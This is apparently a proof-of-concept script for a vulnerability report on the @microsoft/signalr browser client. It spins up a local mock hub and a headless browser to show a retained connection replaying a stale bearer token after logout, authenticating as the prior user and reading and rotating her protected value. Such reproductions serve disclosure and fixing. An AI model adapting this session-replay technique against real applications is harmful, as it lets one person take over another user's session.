const fs = require("node:fs");
const crypto = require("node:crypto");
const http = require("node:http");
const path = require("node:path");
const { chromium } = require("playwright");

const bundlePath = process.env.SIGNALR_BUNDLE;
if (!bundlePath || !fs.existsSync(bundlePath)) {
  throw new Error("SIGNALR_BUNDLE must point to the pinned browser bundle.");
}

const outputDirectory = process.env.SIGNALR_EVIDENCE_DIR
  ? path.resolve(process.env.SIGNALR_EVIDENCE_DIR)
  : path.resolve(__dirname, "evidence");
fs.mkdirSync(outputDirectory, { recursive: true });

const token = "ALICE_SESSION_TOKEN_73e4c2";
const separator = "\x1e";
const connections = new Map();
const negotiateEvents = [];
let alicePayroll = "Kestrel!2026#";

function cookieIdentity(request) {
  const cookie = request.headers.cookie || "";
  if (cookie.includes("app_user=alice")) return "alice@test.com";
  if (cookie.includes("app_user=robert")) return "robert@test.com";
  return "anonymous";
}

function bearerIdentity(request) {
  return request.headers.authorization === `Bearer ${token}`
    ? "alice@test.com"
    : undefined;
}

function requestIdentity(request) {
  return bearerIdentity(request) || cookieIdentity(request);
}

function json(response, status, value, headers = {}) {
  response.writeHead(status, { "content-type": "application/json", ...headers });
  response.end(JSON.stringify(value));
}

function readBody(request) {
  return new Promise((resolve, reject) => {
    const chunks = [];
    request.on("data", (chunk) => chunks.push(chunk));
    request.on("end", () => resolve(Buffer.concat(chunks).toString("utf8")));
    request.on("error", reject);
  });
}

function deliver(connection, message) {
  const payload = `${message}${separator}`;
  if (connection.waitingResponse) {
    clearTimeout(connection.waitingResponse.timeout);
    const waiting = connection.waitingResponse;
    connection.waitingResponse = undefined;
    waiting.response.writeHead(200, { "content-type": "text/plain" });
    waiting.response.end(payload);
  } else {
    connection.pending.push(payload);
  }
}

function complete(connection, invocationId, value) {
  deliver(connection, JSON.stringify({ type: 3, invocationId, result: value }));
}

function fail(connection, invocationId, error) {
  deliver(connection, JSON.stringify({ type: 3, invocationId, error }));
}

function handleMessage(connection, body) {
  for (const raw of body.split(separator).filter(Boolean)) {
    const message = JSON.parse(raw);
    if (message.type === undefined) {
      deliver(connection, "{}");
      continue;
    }
    if (message.type !== 1 || !message.invocationId) continue;

    if (message.target === "GetIdentity") {
      complete(connection, message.invocationId, connection.identity);
    } else if (message.target === "ReadAlicePayroll") {
      if (connection.identity === "alice@test.com") {
        complete(connection, message.invocationId, alicePayroll);
      } else {
        fail(connection, message.invocationId, "Forbidden");
      }
    } else if (message.target === "RotateAlicePayroll") {
      if (connection.identity === "alice@test.com") {
        alicePayroll = String(message.arguments[0]);
        complete(connection, message.invocationId, "rotated");
      } else {
        fail(connection, message.invocationId, "Forbidden");
      }
    } else {
      fail(connection, message.invocationId, "Unknown hub method");
    }
  }
}

const appHtml = `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>SignalR anonymous transition validation</title>
</head>
<body>
  <h1>SignalR anonymous transition validation</h1>
  <p id="user">Signed in as alice@test.com</p>
  <button id="logout">Sign out Alice and continue anonymously</button>
  <button id="restore" disabled>Restart retained connection</button>
  <button id="impact" disabled>Read and rotate Alice payroll</button>
  <pre id="account">Alice hub session is starting</pre>
  <pre id="fresh">Fresh anonymous control has not run</pre>
  <pre id="replay">Retained connection has not restarted</pre>
  <pre id="audit">No replay audit yet</pre>
  <script src="/signalr.js"></script>
  <script>
    const oldHub = new signalR.HubConnectionBuilder()
      .withUrl(location.origin + "/hub", signalR.HttpTransportType.LongPolling)
      .configureLogging(signalR.LogLevel.None)
      .build();

    window.oldHub = oldHub;
    window.freshAnonymousDenied = false;
    window.appReady = oldHub.start().then(() => {
      document.getElementById("account").textContent =
        "Alice hub session connected\\nServer-issued transport token retained";
    });

    async function freshAnonymousControl() {
      const freshHub = new signalR.HubConnectionBuilder()
        .withUrl(location.origin + "/hub", signalR.HttpTransportType.LongPolling)
        .configureLogging(signalR.LogLevel.None)
        .build();
      try {
        await freshHub.start();
        const identity = await freshHub.invoke("GetIdentity");
        document.getElementById("fresh").textContent =
          "UNEXPECTED fresh anonymous connection succeeded as " + identity;
        window.freshAnonymousDenied = false;
      } catch (error) {
        document.getElementById("fresh").textContent =
          "Fresh anonymous connection: denied\\n" + String(error);
        window.freshAnonymousDenied = true;
      } finally {
        await freshHub.stop().catch(() => {});
      }
    }

    document.getElementById("logout").addEventListener("click", async () => {
      document.getElementById("logout").disabled = true;
      await window.appReady;
      await oldHub.stop();
      const response = await fetch("/logout", { method: "POST", credentials: "same-origin" });
      if (!response.ok) throw new Error("Logout failed: " + response.status);
      const state = await fetch("/current-user", { cache: "no-store" }).then((r) => r.json());
      document.getElementById("user").textContent = "Anonymous browser context";
      document.getElementById("account").textContent =
        "Alice session stopped\\nCurrent cookie identity: " + state.identity;
      await freshAnonymousControl();
      document.getElementById("restore").disabled = false;
    });

    document.getElementById("restore").addEventListener("click", async () => {
      document.getElementById("restore").disabled = true;
      await oldHub.start();
      const identity = await oldHub.invoke("GetIdentity");
      document.getElementById("replay").textContent =
        "Browser account: anonymous\\nHub connection identity: " + identity;
      const audit = await fetch("/audit", { cache: "no-store" }).then((r) => r.json());
      const replay = audit.events[audit.events.length - 1];
      document.getElementById("audit").textContent =
        "Cookie identity: " + replay.cookieIdentity + "\\n" +
        "Authorization: " + replay.authorization + "\\n" +
        "Authenticated identity: " + replay.identity + "\\n" +
        "Accepted: " + replay.accepted;
      document.getElementById("impact").disabled = false;
    });

    document.getElementById("impact").addEventListener("click", async () => {
      document.getElementById("impact").disabled = true;
      const before = await oldHub.invoke("ReadAlicePayroll");
      const rotation = await oldHub.invoke("RotateAlicePayroll", "Cinder!2027$");
      const after = await oldHub.invoke("ReadAlicePayroll");
      document.getElementById("replay").textContent =
        "Hub connection identity: alice@test.com\\n" +
        "Read before: " + before + "\\n" +
        "Rotate: " + rotation + "\\n" +
        "Read after: " + after;
    });
  </script>
</body>
</html>`;

const server = http.createServer(async (request, response) => {
  const url = new URL(request.url, "http://127.0.0.1");

  if (request.method === "GET" && url.pathname === "/app.html") {
    response.writeHead(200, {
      "content-type": "text/html; charset=utf-8",
      "set-cookie": "app_user=alice; Path=/; SameSite=Lax",
      "cache-control": "no-store",
    });
    response.end(appHtml);
    return;
  }

  if (request.method === "GET" && url.pathname === "/signalr.js") {
    response.writeHead(200, { "content-type": "text/javascript; charset=utf-8" });
    fs.createReadStream(bundlePath).pipe(response);
    return;
  }

  if (request.method === "POST" && url.pathname === "/logout") {
    json(response, 200, { identity: "anonymous" }, {
      "set-cookie": "app_user=; Path=/; Max-Age=0; Expires=Thu, 01 Jan 1970 00:00:00 GMT; SameSite=Lax",
    });
    return;
  }

  if (request.method === "GET" && url.pathname === "/current-user") {
    json(response, 200, { identity: cookieIdentity(request) });
    return;
  }

  if (request.method === "GET" && url.pathname === "/audit") {
    json(response, 200, { events: negotiateEvents });
    return;
  }

  if (request.method === "POST" && url.pathname === "/hub/negotiate") {
    const cookieAuth = cookieIdentity(request);
    const identity = requestIdentity(request);
    const event = {
      sequence: negotiateEvents.length + 1,
      cookieIdentity: cookieAuth,
      authorization: request.headers.authorization || "none",
      identity,
      accepted: identity !== "anonymous",
    };
    negotiateEvents.push(event);

    if (identity === "anonymous") {
      json(response, 401, { error: "Unauthorized" });
      return;
    }

    const id = `connection-${Math.random().toString(16).slice(2)}`;
    connections.set(id, { identity, pending: [], waitingResponse: undefined });
    json(response, 200, {
      negotiateVersion: 1,
      connectionToken: id,
      accessToken: identity === "alice@test.com" ? token : undefined,
      availableTransports: [{ transport: "LongPolling", transferFormats: ["Text", "Binary"] }],
    });
    return;
  }

  if (url.pathname === "/hub" && ["GET", "POST", "DELETE"].includes(request.method)) {
    const id = url.searchParams.get("id");
    const connection = connections.get(id);
    if (!connection || requestIdentity(request) !== connection.identity) {
      response.writeHead(401);
      response.end("unauthorized");
      return;
    }

    if (request.method === "GET") {
      if (connection.pending.length > 0) {
        response.writeHead(200, { "content-type": "text/plain" });
        response.end(connection.pending.shift());
        return;
      }
      const timeout = setTimeout(() => {
        if (connection.waitingResponse?.response === response) {
          connection.waitingResponse = undefined;
          response.writeHead(200, { "content-type": "text/plain" });
          response.end();
        }
      }, 5000);
      connection.waitingResponse = { response, timeout };
      return;
    }

    if (request.method === "POST") {
      const body = await readBody(request);
      response.writeHead(200, { "content-type": "text/plain" });
      response.end();
      handleMessage(connection, body);
      return;
    }

    connections.delete(id);
    response.writeHead(202);
    response.end();
    return;
  }

  response.writeHead(404);
  response.end();
});

function listen() {
  return new Promise((resolve) => {
    server.listen(0, "127.0.0.1", () => resolve(`http://127.0.0.1:${server.address().port}`));
  });
}

function close() {
  return new Promise((resolve, reject) => {
    for (const connection of connections.values()) {
      if (connection.waitingResponse) {
        clearTimeout(connection.waitingResponse.timeout);
        connection.waitingResponse.response.end();
      }
    }
    server.close((error) => error ? reject(error) : resolve());
  });
}

(async () => {
  const origin = await listen();
  const browser = await chromium.launch({ headless: true });
  const sessionId = crypto.randomUUID();
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 } });
  const page = await context.newPage();
  try {
    await page.goto(`${origin}/app.html`);
    await page.waitForFunction(() =>
      document.getElementById("account")?.textContent.includes("Alice hub session connected"));

    await page.click("#logout");
    await page.waitForFunction(() =>
      document.getElementById("fresh")?.textContent.includes("Fresh anonymous connection: denied"));

    const cookiesAfterLogout = await context.cookies(origin);
    const appCookieAfterLogout = cookiesAfterLogout.find((cookie) => cookie.name === "app_user");

    await page.click("#restore");
    await page.waitForFunction(() =>
      document.getElementById("replay")?.textContent.includes("Hub connection identity: alice@test.com"));

    await page.click("#impact");
    await page.waitForFunction(() =>
      document.getElementById("replay")?.textContent.includes("Cinder!2027$"));

    const freshAnonymousDenied = await page.evaluate(() => window.freshAnonymousDenied === true);
    const anonymousDeniedEvent = negotiateEvents.find((event) =>
      event.cookieIdentity === "anonymous" &&
      event.authorization === "none" &&
      event.accepted === false);
    const anonymousReplayEvent = [...negotiateEvents].reverse().find((event) =>
      event.cookieIdentity === "anonymous" &&
      event.authorization === `Bearer ${token}` &&
      event.identity === "alice@test.com" &&
      event.accepted === true);

    const assertions = {
      aliceWasInitiallyPrimed: negotiateEvents.some((event) =>
        event.cookieIdentity === "alice@test.com" && event.identity === "alice@test.com" && event.accepted),
      appCookieClearedBeforeAnonymousControl: appCookieAfterLogout === undefined,
      freshAnonymousConnectionDenied: freshAnonymousDenied && Boolean(anonymousDeniedEvent),
      anonymousReplaySentStaleAliceBearer: Boolean(anonymousReplayEvent),
      anonymousReplayAuthenticatedAsAlice: anonymousReplayEvent?.identity === "alice@test.com",
      protectedValueReadAndRotated: alicePayroll === "Cinder!2027$",
    };

    const evidence = {
      sessionId,
      component: "@microsoft/signalr",
      targetRevision: "eaa350d1b3433cb72cdc1c80529274914e73374e",
      browser: { name: "Chromium", version: browser.version(), headless: true },
      staleToken: token,
      browserShellAccountAfterLogout: "anonymous",
      cookiesAfterLogout,
      negotiateEvents,
      initialPayroll: "Kestrel!2026#",
      rotatedPayroll: alicePayroll,
      assertions,
    };

    if (Object.values(assertions).includes(false)) {
      throw new Error(`Assertion failed: ${JSON.stringify(assertions)}`);
    }

    fs.writeFileSync(
      path.join(outputDirectory, "runtime-anonymous-prn.json"),
      `${JSON.stringify(evidence, null, 2)}\n`,
    );
    fs.copyFileSync(__filename, path.join(outputDirectory, "browser-poc.cjs"));
    process.stdout.write(`${JSON.stringify({ origin, outputDirectory, evidence }, null, 2)}\n`);
  } finally {
    await context.close();
    await browser.close();
    await close();
  }
})().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
